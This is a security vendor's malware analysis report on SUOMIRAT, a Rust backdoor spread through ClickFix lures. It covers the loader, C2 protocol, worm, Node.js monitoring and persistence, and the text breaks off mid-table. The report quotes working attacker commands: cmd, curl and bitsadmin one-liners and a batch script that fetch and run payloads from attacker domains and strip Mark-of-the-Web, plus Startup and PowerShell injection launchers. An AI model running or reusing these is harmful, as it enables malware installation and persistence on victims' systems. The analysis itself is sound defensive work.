---
title: "SUOMIRAT: Meet the Rust backdoor distributed via KongTuke with worm capabilities"
source: https://www.elastic.co/security-labs/threat-command/suomirat-rust-backdoor-clickfix-kongtuke
source_host: www.elastic.co
clip_date: 2026-12-19T02:19:43+08:00
trace_id: 8397c19f-6254-42a5-933e-ca52d10570b4
content_hash: 0834f1aa956de1f2bf2646b5b1b737e787860368c4ef3c784139bd5418664cf6
status: synced
tags: []
series: null
feed_source: Elastic Security Labs
ai_summary: null
ai_summary_style: null
images_status:
  total: 14
  succeeded: 14
  failed_urls: []
notion_page_id: 43a75244-d011-8184-ad64-ee7311d98f78
ioc:
  cves: []
  cwes: []
  hashes:
    - 0a24f3799389010ffe3dccbca13fa9d4a91c429d1e7db5f25a9293263d546dc5
    - 0fa6f0913269fa1390ec1ee288d023b336c2d87ba0b1c06cc5806ae39931ed81
    - 101415ccdb892b1d2b567fc719afc063f7844ca517a919a2452989b74f138b1e
    - 182464195b349309998c3eb07ae16e5fcaa12867f16089c6d946880c9a3ea87c
    - 2e6d1fbb7b63f4f284931d61a4fe8d7ca796812d14350289e5cab82e9862b48f
    - 3a96d529ea67bc69bc71fbfb5059e5c4
    - 705127c9730dcdebfa0f30103952107098d164d1941c400ea1f3ff454951c225
    - 8232e7c54717dd64532a0942a2e16d59c9713ba73ad4028922b039527515d0b1
    - 84b732858159de26ba44b079870cdea0e90583c0165e85a840108ec8039ed775
    - 8b2658a47e119be434d91ef43784de82426265541f871adf2d28f03a1f3418ce
    - aa0507d4629f1d74a13bc9b78d486322b9ede87c48d925bff6c4044589e8d43a
    - bea2310036b9258dde41df42300ee4ba
    - cc35a8c69dec2140c8df50c95ba3b0faa2b83e794846c067265f619966086372
    - dea7885448e9a75ab45bd0b08a01f548c37e7d012cd519c4b8a85941d359e26b
    - eaf2d843dc23f62130e16e24eeb9025b11bcacb951e8b06e69864aa316e6bd5a
    - ed3c5de5a9a9a3082b3e66d3138e866d26435b3a9eb518ebc05d4242ea77cfa0
  domains:
    - authmail8781.net
    - basebyte4241.com
    - cdnbox7258.com
    - cdnhash8202.com
    - corecrypt2705.net
    - glegchner.com
    - globalupdate7834.net
    - linkbyte9229.net
    - microrun2689.net
    - stattoken7426.com
    - syncjob4080.com
    - syncservice9638.com
    - webupdate6281.net
  tools: []
  techniques: []
---

Elastic Security Labs Threat Command is tracking SUOMIRAT, a new Rust-based backdoor distributed through ClickFix social engineering lures delivered via [KongTuke](https://malpedia.caad.fkie.fraunhofer.de/details/js.kongtuke), a [Traffic Distribution System](https://www.infoblox.com/blog/threat-intelligence/from-click-to-chaos-bouncing-around-in-malicious-traffic-distribution-systems#:~:text=via%20a%20TDS.-,What%20are%20Traffic%20Distribution%20Systems%20\(TDSs\)%3F,-If%20you%20have) (TDS). Unit 42 published [indicators](https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2026-08-12-ClickFix-Campaign-Abuses-Mozilla-Firefox-Binary.txt?utm_campaign=tti_clickfix-kongtuke) for an earlier version of this family in August; since then, the family has evolved by adding new capabilities, including a worming module, a persistence management framework, and a Node.js monitoring component.

SUOMIRAT is delivered as a malicious loader DLL that decrypts, decompresses, and manually maps an embedded Rust agent into memory. Observed samples abuse a legitimately signed Embarcadero binary as the host executable that runs the loader DLL. Both the infection chain and backdoor independently use a domain generation algorithm (DGA) for C2 communications. Our team registered several sinkhole domains during this REF1732 investigation to gain insights on active infections.

SUOMIRAT’s Node.js monitoring capability appears designed to observe implants related to NodeSnake and InterlockRAT, malware families associated with Interlock ransomware operations. Its system profiling, command execution, and worm/propagation capabilities could support an initial access broker’s workflow. While our insight into this campaign represents a slice of a broader operation, we hope that publishing our analysis and sharing indicators helps defenders protect their environments and raises the cost for this threat actor.

## Key takeaways

-   KongTuke-delivered ClickFix lures distribute SUOMIRAT, which combines a custom loader with a new Rust-based backdoor agent
-   SUOMIRAT includes an operator-triggered worm module and a framework for managing persistence
-   SUOMIRAT’s monitoring component appears focused on NodeSnake and InterlockRAT-related implants
-   DGA-generated candidate C2 domains that overlap with observed delivery domains, providing opportunities to track and disrupt the campaign

## REF1732 campaign overview

### How the ClickFix infection chain with KongTuke works

This REF1732 investigation began with Elastic endpoint telemetry showing a sandbox detonation of an unknown sample. During initial triage, we flagged several interesting features, including a worm component. After reviewing the lack of public reporting and no family name, we decided to dig deeper into the malware and campaigns.

In this campaign, KongTuke delivered ClickFix lures through compromised websites. These lures instructed visitors to execute commands that initiated the SUOMIRAT infection chain.

Previous research by [K.K. Bourdakos](https://kbourdakos.gr/articles/supply-chain-clickfix-rotating-c2-wordpress-backdoor.html) documented WordPress implants that consult a controller endpoint at `glegchner[.]com/ads.php`. The controller supplies the latest KongTuke JavaScript loader location as a Base64-encoded URL, allowing the operators to update the code delivered to visitors without modifying the implant on each compromised site. The loader domains and script resource paths also rotate over time.

Depending on the implant, the browser either loads JavaScript directly from an external delivery host or retrieves it through a first-party path such as `/asset-cache/fjs`. In the latter case, the compromised website proxies requests to the adversary’s infrastructure, making the malicious content appear to originate from the infected site. [Ohey’s investigation](https://ohey.ca/research/kongtuke-canada-dry-clickfix/) documented both of these approaches.

To investigate the web-based delivery chain, we searched [urlscan.io](http://urlscan.io/) for `filename:"/asset-cache/fjs"` to identify candidate websites serving the KongTuke loader. We then visited selected sites and examined the loader served from that endpoint. Following the associated ClickFix delivery chains then led to SUOMIRAT payloads.

![Example of visiting a website infected with KongTuke](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/f016952365435ae5.png)

We also reproduced the observed delivery flow by simulating the loader’s API workflow with a custom client. Starting with the controller endpoint `glegchner[.]com/ads.php`, the client resolved the latest loader script URL and identified its associated API endpoints.

![Snippet of retrieved KongTuke script](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/22d5dffc997af0cb.png)

It then requested a fresh session token, calculated the required nonce, and submitted synthetic browser fingerprint data to the `verify` endpoint. For accepted sessions, it used the returned command token to query the `status` endpoint and decode the clipboard command. The recovered clipboard commands matched the paste-and-run patterns previously observed on the compromised websites.

Below are a few variations of the paste-and-run commands:

```dockerfile
cmd /v /c "set y=//syncjob4080[.]com/ue/c/qLtL4hVr&set z=%PUBLIC%\z.bat&for %o in (silent show-error location http1.1 ssl-no-revoke proxy-anyauth) do echo %~o>>!z!.cfg&for %c in (c?rl.?xe) do %c -K !z!.cfg -m90 -U : -o !z! https:!y!&!z!"

cmd /c start /wait /min cmd /c "cd %APPDATA%\Microsoft\Windows\Themes&(echo.url https://cdnbox7258[.]com/ue/c/Vp8d6FAo)|%WINDIR%\System32\curl.exe -K- -m90 -U SSL http1.1 -ssl-no-revoke --proxy-anyauth -oz.bat&z.bat"

cmd /c start "" /min cmd /c bitsadmin /transfer j https://linktrust1611[.]com/ue/c/4AVJfod7 "%TEMP%\4AVJfod7.cmd" ^>"%TEMP%\b.log" 2^>^&1 ^& "%TEMP%\4AVJfod7.cmd"
```

The copied commands fetch a bootstrap script from `/ue/c/<identifier>`, which is responsible for obtaining the executable host and the SUOMIRAT module through two related routes on the delivery service:

| Route | Role in delivery chain | |:---- |:---- | | `/ue/c/<identifier>` | Retrieves the bootstrap script | | `/ue/x/<identifier>` | Retrieves a benign executable host, saved as `vclreg.exe` (Renamed signed Embarcadero program) | | `/ue/b/<identifier>` | Retrieves the SUOMIRAT module, saved as `vclx370.dat` or `vclx370.bpl` |

Below are a few variations of the bootstrap scripts that we observed:

![Bootstrap script variants](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/37e725264d97f9b2.png)

Notably, the observed payload delivery domains match those generated by SUOMIRAT’s Domain Generation Algorithm (DGA) for implant C2 discovery. We examine this shared domain-generation scheme and the infrastructure overlap in the upcoming sections.

### SUOMIRAT: Campaign associations and overlaps

SUOMIRAT has been observed being distributed through KongTuke, a traffic distribution system that uses compromised websites to present selected visitors with ClickFix lures. Ohey independently [documented](https://ohey.ca/research/kongtuke-canada-dry-clickfix/) KongTuke delivering `vclreg.exe` and `vclx370.bpl` from `syncservice9638[.]com`.

Unit 42 [reported](https://raw.githubusercontent.com/PaloAltoNetworks/Unit42-timely-threat-intel/main/2026-08-12-ClickFix-Campaign-Abuses-Mozilla-Firefox-Binary.txt) an earlier variant of this family, also delivered through ClickFix paste-and-run lures, but executed through DLL sideloading with a signed Mozilla Firefox binary. Unit 42 refers to that malware as KongTuke; we track KongTuke as the delivery layer and the backdoor as `SUOMIRAT`. The two share `SUOMI_` environment variables, the `suomi_com_guard_` mutex prefix, and the `/agent/v2/handshake` endpoint.

A public sandbox [execution](https://tria.ge/261110-v6p1tshd43/behavioral1) provides evidence of a direct SUOMIRAT-to-MINTSLOADER association. In that execution, a SUOMIRAT-associated binary communicated with `/agent/v2/` C2 endpoints and initiated encoded PowerShell that contacted a canonical MINTSLOADER `/1.php?s=` endpoint. This supports an execution chain in which SUOMIRAT launches MINTSLOADER, potentially through operator tasking, although the originating task message was not recovered. The families have distinct architectures and DGA implementations and should be tracked separately.

The resulting model places KongTuke at the delivery layer, SUOMIRAT as a persistent backdoor capable of executing additional tooling, and MINTSLOADER as an optional downstream loader. Recorded Future [documents](https://www.recordedfuture.com/research/uncovering-mintsloader-with-recorded-future-malware-intelligence-hunting) MINTSLOADER delivering GhostWeaver, StealC, and modified BOINC payloads. SUOMIRAT also contains monitoring logic targeting implants related to [NodeSnake and InterlockRAT](https://www.ibm.com/think/x-force/interlock-and-rhysida-within-the-ransonware-ecosystem), but current evidence does not establish that SUOMIRAT installs those families.

## SUOMIRAT analysis

SUOMIRAT uses a two-stage architecture with a loader and agent; the first-stage loader contains an encrypted, compressed agent DLL that is reconstructed and manually mapped into its own process. After initialization, execution transfers to the agent’s `Start` export, where C2 communication and task processing occur.

Based on our analysis after the ClickFix/KongTuke delivery, victims are instructed to paste a command via the Run dialog that fetches a Batch script; these are used to set up the SUOMIRAT infection. There are different variations in the campaigns, but below is one example:

```bash
@echo off
set "d=%APPDATA%\Microsoft\Windows\Themes"
md "%d%" 2>nul
cd /d "%d%"
curl.exe -sSL --http1.1 --ssl-no-revoke --max-time 90 -o vclreg.exe https://syncservice9638[.]com/ue/x/1NbFtKtI <nul
curl.exe -sSL --http1.1 --ssl-no-revoke --max-time 90 -o vclx370.bpl https://syncservice9638[.]com/ue/b/1NbFtKtI <nul
del /q vclreg.exe:Zone.Identifier 2>nul
del /q vclx370.bpl:Zone.Identifier 2>nul
>t echo 1NbFtKtI syncservice9638[.]com
if exist vclreg.exe start "" /min vclreg.exe -q vclx370.bpl 
```

The above commands are used to perform the following actions:

-   Stage the working directory for SUOMIRAT under the path (`%APPDATA%\Microsoft\Windows\Themes`)
-   Leverages `curl.exe` to download `vclreg.exe` (renamed signed Embarcadero loader binary)
-   Uses `curl.exe` to download `vclx370.bpl` (SUOMIRAT)
-   Deletes the NTFS Alternate Data Stream (`Mark-of-the-Web`); this removes the browser/Internet download flag, which can help bypass various detections such as SmartScreen
-   SUOMIRAT uses a configuration file (`t`) that holds the C2 domain and campaign/victim token
-   Executes `vclreg.exe` minimized, passing the SUOMIRAT payload as a command-line argument (`start "" /min vclreg.exe -q vclx370.bpl`). The command-line argument (`-q`) specifies the quiet registration mode; while it might look like COM registration, it ends up using `LoadLibraryW` / `GetProcAddress` under the hood that calls the `DllRegisterServer` export on the provided DLL.

![Directory listing of the malware working directory](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/fa55913559e83582.png)

The SUOMIRAT malware is delivered in two stages: a loader and an agent. The loader reads its configuration from a set of runtime environment variables:

| Variable | Purpose | |:---- |:---- | | `SUOMI_H` | C2 host | | `SUOMI_K` | Campaign token | | `SUOMI_AGENT` | Signals child process to load the agent directly | | `SUOMI_BROWSER` | Activates browser-hosted execution mode | | `SUOMI_WORKER` | Signals stdio task execution subprocess mode |

The loader sources `SUOMI_H` and `SUOMI_K` from a plaintext sidecar file named `t`, located in the same directory as the loader. The file contains a single line in the format `<campaign_token> <C2_host>`; the first space-delimited token maps to `SUOMI_K`, and the second maps to `SUOMI_H`.

![Sidecar config file](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/f31d0a61e7163c12.png)

If valid environment variables are already present, they take priority over the file. If neither source provides a valid configuration, SUOMIRAT falls back to the DGA to generate C2 candidates. The family name is derived from these values along with build artifact paths embedded in the Rust binary:

`C:\Users\n\Desktop\work\suomimania\eu\implant\target\phantom\build\transport-8dd81f4f5a06aa3c\out/c2.protocol.v2.rs`

One toolmark left by the developer is a built-in diagnostic log written in real time to a local file (`v.txt`). This log is likely used during development to trace execution flow and troubleshoot issues; we expect this logging to be removed or disabled in future builds. Each tag represents real-time behavior; for example, the tags `map` and `map.ok` provides status updates on memory mapping the payload.

![Diagnostic log for real-time activity using tags](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/4c1778a499b5e253.png)

SUOMIRAT’s execution requires three files to be present in the malware’s working directory (`%APPDATA%\Microsoft\Windows\Themes\`): the loader (`vclreg.exe`), the encrypted payload (`vclx370.dat`), and a plaintext configuration file named `t` containing the campaign token and C2 host.

SUOMIRAT uses environment variables to control execution modes; when `SUOMI_WORKER=1` is set, child processes enter a small task execution loop rather than initializing as a full C2 agent.

#### Mutex

SUOMIRAT enforces single-instance execution via a global mutex named `Global\<hash>`, where the hashing [algorithm](https://www.elastic.co/security-labs/threat-command/suomirat-rust-backdoor-clickfix-kongtuke#appendix) is a modified FNV1a combining the string `suomi_com_guard_` with the host’s computer name encoded as UTF-16. On our lab machine (`DESKTOP-QV4TDIE`), this produces `Global\eca492c96f13c401`.

![Mutex used by SUOMI](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/2230a7cca2efac10.png)

#### Agent vs Browser modes

SUOMIRAT supports both ordinary host-process execution and browser-hosted execution. The runtime environment variables `SUOMI_AGENT` and `SUOMI_BROWSER` identify the execution role and control the loader behavior.

| Mode | Loader behavior | |:---- |:---- | | Neither flag enabled | Enters the child-process watchdog | | `SUOMI_AGENT=1` | Unpacks and starts the embedded agent in the current process | | `SUOMI_BROWSER=1` | Runs the agent inside the browser process |

In the ordinary watchdog path (neither flag set), the loader launches another copy of its host executable `vclreg.exe` with `-q` and the sibling `vclx370.dat` path. It temporarily sets `SUOMI_AGENT=1` so the child inherits the direct-loading mode, then resets the parent’s value to 0. If child creation fails, the watchdog falls back to loading the agent in the parent instead.

Browser-hosted execution is supported through investigation of [PowerShell launchers](https://www.virustotal.com/gui/search?query=content%3A%7B24656e763a53554f4d495f42524f575345523d273127%7D) recovered from VirusTotal. The [launcher script](https://www.virustotal.com/gui/file/c5d2dd0451628acefabebcbb83140ba0b3dcd31053d7e92434edc218ac754227) first locates a browser executable, sets `SUOMI_BROWSER=1`, and creates a new suspended headless browser using `%LOCALAPPDATA%\Microsoft\Windows\Explorer\b0` as its profile.

The launcher then decompresses a Base64- and Gzip-packed x64 shellcode, and appends a tiny configuration: a `WX1` marker containing a mode and two UTF-16LE strings for the DLL path or URL path for the SUOMIRAT module (`vclimg370.bpl` / `vclx370.dat`).

The browser-path launchers support two SUOMIRAT DLL sources:

-   URL mode: writes a reusable file-mode `wx.ps1` in the Themes directory, then downloads the SUOMIRAT DLL over HTTPS and attempts to cache it as `%APPDATA%\Microsoft\Windows\Themes\vclimg370.bpl`.
-   File mode: loads an already staged BPL at the same path `%APPDATA%\Microsoft\Windows\Themes\vclimg370.bpl`.

It then allocates memory inside the browser process, saves 16 bytes of its original entry point, writes the shellcode and its configuration, and redirects startup to the shellcode via a 14-byte jump before resuming the thread.

![Patched entry point for msedge.exe](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/403916548f00030f.png)

The shellcode restores the original entry bytes and attempts to start a loader worker alongside normal browser startup. It manually maps the configured SUOMIRAT module into the browser’s private memory region, then calls the module’s entry point and its `DllRegisterServer` export, unpacking the agent component in memory.

#### How the SUOMIRAT gets unpacked in memory

The SUOMIRAT loader stage reconstructs an embedded, encrypted payload from 303 constant-building routines, each applying a per-chunk linear congruential generator (LCG) and XOR transformation to recover the ciphertext. It reconstructs a fixed 128-bit key (`bea2310036b9258dde41df42300ee4ba`) and 128-bit counter (`3a96d529ea67bc69bc71fbfb5059e5c4`), then decrypts the 625 KB buffer using Speck128/128 in CTR mode. The decrypted buffer is then passed through a custom LZSS-style decompressor to recover the final PE payload. The loader maps the Rust payload directly into its own process using `NtCreateSection` and `NtMapViewOfSection,` bypassing the Windows image loader.

![Payload unpacking steps](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a6d854de5c624bae.png)

#### C2 communications

SUOMIRAT communicates over HTTPS using WinHTTP. During initialization, the client contacts the API endpoint (`/agent/v2/handshake`), generates an ephemeral X25519 key pair, and performs key agreement against an embedded server public key. A transcript-bound HKDF-SHA256 derivation produces four directional keys with separate encryption and nonce keys for each direction. These keys authenticate and encrypt all subsequent traffic with ChaCha20-Poly1305. Subsequent beacons to `/agent/v2/beacon` carry protobuf-encoded tasking inside an [AEAD-encrypted](https://www.rfc-editor.org/info/rfc8439/) frame. Task results return via `/agent/v2/result` for small payloads or are chunked across for large artifacts such as screenshots or exfiltrated files. The implant supports system proxy, PAC auto-configuration, and SOCKS4/5 for transport, with server-controlled jitter applied to reconnect intervals.

Below are the API endpoints used in the SUOMIRAT malware

| Endpoint | Purpose | |:---- |:---- | | `/agent/v2/handshake` | Key exchange, returns session | | `/agent/v2/beacon` | Check-in and task fetch | | `/agent/v2/task-ack` | Task accepted | | `/agent/v2/result` | Small results | | `/agent/v2/result-chunk/{start,append,finish}` | Chunked large results (screenshots, files) |

#### Discovery / enumeration

Before the C2 handshake, SUOMIRAT performs host discovery by collecting the following information:

-   Enumerates all running processes via `CreateToolhelp32Snapshot`
-   Collects the local IP address via `GetIpAddrTable` along with the IP routing table via `GetIpForwardTable`
-   Grabs the first Microsoft Windows account email address via registry key path (`HKCU\Software\Microsoft\IdentityCRL\StoredIdentities`)
-   Checks for domain membership via `NetGetJoinInformation`; uses the `USERDOMAIN` environment variable as a fallback
-   Grabs Windows OS build information via `RtlGetVersion`
-   Checks integrity level via `OpenProcessToken` / `GetTokenInformation`
-   Retrieves host name via `GetComputerNameExW`

SUOMIRAT also collects hardware-identification data leveraging `GetSystemFirmwareTable` with the `RSMB` provider to retrieve SMBIOS data. SUOMIRAT extracts the manufacturer, product name, and 16-byte System UUID. The malware sets a flag if any of the following manufacturer strings are matched against the following list:

-   `amazon ec2`,`bochs`, `google` `compute`, `hyper-v`, `innotek`, `kvm`, `parallels`, `qemu`, `vbox`, `virtualbox`, `vmware`, `xen`

At the end of this enumeration stage, SUOMIRAT checks for a local marker file `C:\somedaysomeyear.VON`. If present, it appends the string (`von`) to the `smbios_product` field sent to the C2 server, and upon a successful handshake, SUOMIRAT writes the string “ `ok\n”` to a file (`success.txt`) in the malware’s working directory. This appears to be a validation step, likely used by the developer to test the C2 handshake while receiving back telemetry.

#### Task handler

SUOMIRAT implements a structured task-dispatching system that routes work items to specialized handlers based on task type. The following table outlines the observed task types during our analysis:

| Task Type | Description | |:---- |:---- | | `cmd` / `shell` | Executes command-shell operations and collects output | | `powershell` | Execute PowerShell commands | | `exec` | Uses `CreateProcessW` without `cmd.exe` shell | | `file` | Performs file system operations (read, write, list, delete) | | `screenshot` | Captures a screenshot of the desktop | | `bof` | Loads and executes a Beacon Object File (COFF) | | `worm` | Invokes network/share discovery and propagation including file staging, script injection | | `sleep` | Sleep tasking including sleep obfuscation technique similar to Ekko/Foliage | | `persist_scan` | Examines potential persistence locations, reports back candidates | | `persist` | Installs persistence from different options | | `persist_remove` | Remove persistence |

### SUOMIRAT features

The following sections highlight the most notable components of the malware:

#### Worm

The worm module stands out as a unique capability, not often seen in commodity malware. The feature is operator-driven by a dedicated task, meaning it does not execute automatically on infection. While we have not observed it in telemetry, it suggests SUOMIRAT operators have an option in compromised networks to significantly complicate containment for targeted organizations.

Below is a visual diagram that helps depict the workflow:

![Worm module workflow](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/2bc0a5450c062b3b.png)

We have broken our analysis of this module into the following phases:

##### Phase 1 - Network reconnaissance

After the operator delivers the worm task via the C2, SUOMIRAT begins host discovery by enumerating local network adapters via `GetAdaptersInfo` to retrieve subnet and interface information. Next, the malware reads the ARP cache via `GetIpNetTable` to identify nearby hosts that have recently communicated with the victim machine. The malware correlates these ARP entries against local subnets to build a deduplicated candidate host list for targeting. Each candidate is then probed on TCP port `445`, up to 13 candidates at a time; responding hosts move to the next phase.

##### Phase 2 - Network share/active directory discovery

For SMB-reachable hosts, SUOMIRAT enumerates network shares using `NetShareEnum` and constructs UNC paths from the returned share names. The malware excludes the following names from the propagation candidates using case-insensitive comparisons:

-   `IPC$`
-   `ADMIN$`
-   `PRINT$`
-   `FAX$`
-   Names beginning with `SMS` and ending with `$`

Any remaining paths undergo directory/metadata checks along with deduplication. If a `C$` administrative share is selected, SUOMIRAT follows a special staging path that enumerates user directories under `\\<host>\C$\Users`. For eligible profiles, it attempts to stage its files in the found user folders under `AppData\Roaming\Microsoft\Windows\Themes\`.

In Active Directory environments, SUOMIRAT collects domain information as part of this host inventory check. It queries domain trust information via `DsEnumerateDomainTrustsW`, and attempts to determine the domain’s computer population using `NetQueryDisplayInformation`, membership of the `Domain Computers` group, or an LDAP search for computer objects. Diagnostic markers such as `facts.trusts` and `facts.ad` record these attempts and their results.

##### Phase 3 - Host binary acquisition

When SUOMIRAT identifies a writable candidate root, it prepares the companion executable required for propagation. It first checks a locally cached file (`vclimg370-host.exe`); if the file is missing, it attempts to retrieve a replacement using `curl.exe` and uses the DGA function to generate the domain for that time window.

##### Phase 4 - Staging on writable share

Once a usable executable is available, SUOMIRAT tests each candidate root by attempting a one-byte write to `.vclimg370.tmp`. If the initial attempt fails, it retries using an existing `Users\Public` subdirectory; successful probe files are deleted. For the roots that pass, SUOMIRAT attempts to stage `vclreg.exe` (launcher) and the malicious DLL `vclx370.dat` (SUOMIRAT) to the selected filesystem roots. For the `C$` execution branch, SUOMIRAT places these files in eligible users’ Windows Themes directories and writes the file (`ThemeCache.cmd`) to the users' Startup folders. This new entry establishes a potential logon-triggered execution mechanism, provided all file system and file-write permissions succeed.

Below is the contents of the Startup batch script (`ThemeCache.cmd`):

```sql
@echo off
rem vclimg370
start "" /min "<staging-directory>\vclreg.exe" -q "<staging-directory>\vclx370.dat"
rem vclimg370-end
```

At this stage of the staging workflow, SUOMIRAT scans the share candidates for existing scripts it can inject into to further propagate the malware. The following script extensions are targeted:

-   `.bat`, `.cmd`, `.ps1`, `.vbs`, `.vbe`, `.js`, `.jse`

For each matching file under ~1 MB, the malware inserts a language-specific launch block between markers (`vclimg370` / `vclimg370-end`), leaving the original script untouched.

Below is an example for the PS1 wrapper:

```powershell
# vclimg370
Start-Process -WindowStyle Hidden -FilePath 'powershell' -ArgumentList '-c','<generated bootstrap>'
# vclimg370-end
<original PowerShell script content>
```

SUOMIRAT’s worm module provides significant lateral movement capabilities. A single operator task can initiate host and share discovery, file staging, and the creation of Startup launchers or modifications to existing scripts, positioning SUOMIRAT to execute on additional hosts when permissions and network connectivity allow.

#### NodeJS monitoring

SUOMIRAT includes a selective Node.js surveillance module that combines native process and connection monitoring with JavaScript instrumentation. The implant runs a continuous polling loop that enumerates all running processes looking for `node.exe`. When the malware finds one, it retrieves the list of TCP connections via `GetExtendedTcpTable` and walks through every established connection owned by that process. For each connection, it checks the remote IP address against a hard-coded list containing the following six IP addresses:

-   `62.3.53[.]87`
-   `146.70.139[.]165`
-   `86.106.87[.]134`
-   `91.190.100[.]45`
-   `89.106.83[.]100`
-   `82.102.16[.]46`

An established Node.js connection to a listed address activates increased monitoring. In addition to IP checks, this module can also be activated if the host’s computer name matches the hardcoded value (`AUS1-WHSE-012`). If the hostname matches, the monitoring enters an active state without requiring any `node.exe` process or establishing connections to the previous IPs.

Once monitoring is enabled, SUOMIRAT identifies candidate scripts by extracting existing file arguments from `node.exe` command lines and through scans of `%LOCALAPPDATA%\node`, `%LOCALAPPDATA%\Temp`, `%PUBLIC%`, and `%TEMP%`, looking for files with `.js`, `.cjs`, `.mjs,` or `.odf` extensions. These directory scans can identify candidates without a running Node.js process.

Before modifying a candidate script file, SUOMIRAT searches a lowercased representation of its first 8 kilobytes for these substrings:

-   `a0_0x` - JavaScript obfuscator prefix
-   `websocket` - WebSocket-related identifiers
-   `encryptdata` - encryption-method identifiers
-   `fromdata` - message construction identifiers
-   `socks5` - SOCKS proxy-related identifiers

If there are any substring matches, SUOMIRAT prepends a monitoring hook to the matching script. When a modified script next executes, the hook wraps selected Node.js APIs to log child-process commands and arguments, available input/output streams, filesystem paths, and network connections and selected request data.

The hook also intercepts selected Buffer reads and writes and records values at fixed offsets. It then logs selected `Buffer.from()` inputs or the contents of matching-size allocations. This pattern is consistent with attempts to capture message headers and related message-body data. We examine this pattern’s relationship to known JavaScript implants in the following section.

Captured events are appended as JSONL records to `%LOCALAPPDATA%\Microsoft\Windows\Explorer\b0\thumbcache_idx.db`. SUOMIRAT then reads those records and packages them into a compressed, encrypted blob that gets sent to the C2 server.

![Hostname check and Node.js monitoring in SUOMIRAT](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/bb6202c0b22662b4.png)

#### Links to NodeSnake and InterlockRAT

[IBM X-Force distinguishes](https://www.ibm.com/think/x-force/interlock-and-rhysida-within-the-ransonware-ecosystem) NodeSnake from InterlockRAT: NodeSnake primarily downloads additional payloads, while InterlockRAT provides fuller backdoor functionality, including reverse shells and SOCKS5 proxying. We statically compared JS-B59, our temporary descriptor for a NodeSnake-shaped JavaScript sample, with two samples explicitly identified in IBM’s report and [indicator list](https://github.com/XFTI-MalwareThreatResearch/threat-research-blogs/blob/main/interlock-rhysida/IOCs.txt):

| Comparison sample | SHA-256 | |:---- |:---- | | JS-B59, build `59` | `eaf2d843dc23f62130e16e24eeb9025b11bcacb951e8b06e69864aa316e6bd5a` | | IBM-identified NodeSnake, build `36` (`0x24`) | `705127c9730dcdebfa0f30103952107098d164d1941c400ea1f3ff454951c225` | | IBM-identified InterlockRAT, build `4` | `dea7885448e9a75ab45bd0b08a01f548c37e7d012cd519c4b8a85941d359e26b` |

JS-B59 closely matches IBM's NodeSnake sample: both use nested `other` metadata containing `version_build`, a generated `local_id`, `vendor_id=43` (`0x2B`), `runas`, and `type_file=JS`, plus matching command IDs `0` to `8`. JS-B59 and IBM's NodeSnake sample use the same message-packaging structure, despite different encryption algorithms. All three scripts also share a distinctive time-based request-token algorithm, providing another implementation link.

Three fallback C2 addresses configured in JS-B59: `146.70.139[.]165`, `62.3.53[.]87`, and `86.106.87[.]134`, also match SUOMIRAT’s watchlist exactly.

![JS-B59’s embedded configuration](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c4760fd3c0aa55f2.png)

SUOMIRAT’s hooks recognize the same message header layout used by IBM's InterlockRAT sample and attempt to capture the header fields and associated message body data. They watch JavaScript Buffer reads and writes for a message ID, payload length, and command type at offsets `0`, `4`, and `8`, matching the sample's nine-byte plaintext header. SUOMIRAT also labels captured child-process I/O with `160` (`0xA0`), the value InterlockRAT uses for its `TERMINAL` command.

![SUOMI’s monitoring hook (left) and InterlockRAT’s message construction (right)](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/40c3b58c9cbe007e.png)

SUOMIRAT’s substring checks (`encryptdata`, `fromdata`, `websocket`, `a0_0x`, `socks5`) also suggest an interest in obfuscated JavaScript and WebSocket/SOCKS functionality, which are present in InterlockRAT, but they are not family-specific.

We therefore assess with high confidence that SUOMIRAT’s monitoring capability targets JavaScript implants related to NodeSnake and InterlockRAT.

#### Persistence

SUOMIRAT incorporates a persistence framework that inventories a broad range of registry, startup-folder, scheduled task, Group Policy, and other locations. By using these three commands (`persist_scan`, `persist`, `persist_remove`), the operator can inspect potential persistence opportunities, attempt installation, and request removal.

SUOMIRAT scans these persistence locations for existing commands, scripts, and shortcuts, then evaluates candidates based on target type, existence, and access rights. Depending on the mechanism, it checks access to the referenced file or registry entry. Eligible candidates are passed to the malware for further selection; discovering a candidate does not necessarily mean the persistence mechanism will be used.

The following persistence locations are checked:

| Mechanism | Persistence Location | | ----- | ----- | | Run keys | Under both HKCU and HKLM:  
`Software\Microsoft\Windows\CurrentVersion\Run`  
`Software\Microsoft\Windows\CurrentVersion\RunOnce`  
`Software\Microsoft\Windows\CurrentVersion\RunOnceEx`  
`Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run`  
`Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run`  
`Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce` | | Winlogon | Under both HKCU and HKLM:  
`Software\Microsoft\Windows NT\CurrentVersion\Winlogon -> Shell, Userinit` | | Legacy Windows startup hooks | `HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows -> Load, Run` | | User environment / command / screensaver hooks | `HKCU\Environment -> UserInitMprLogonScript`  
`HKCU\Software\Microsoft\Command Processor -> AutoRun HCKU\Control Panel\Desktop -> SCRNSAVE.EXE` | | Active Setup | `HKLM\Software\Microsoft\Active Setup\Installed Components\` | | Scheduled tasks | `%WINDIR%\System32\Tasks` | | Startup folders | `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup`  
`%PROGRAMDATA%\Microsoft\Windows\Start Menu\Programs\StartUp` | | Microsoft Office | `%APPDATA%\Microsoft\Word\STARTUP %APPDATA%\Microsoft\Excel\XLSTART`  
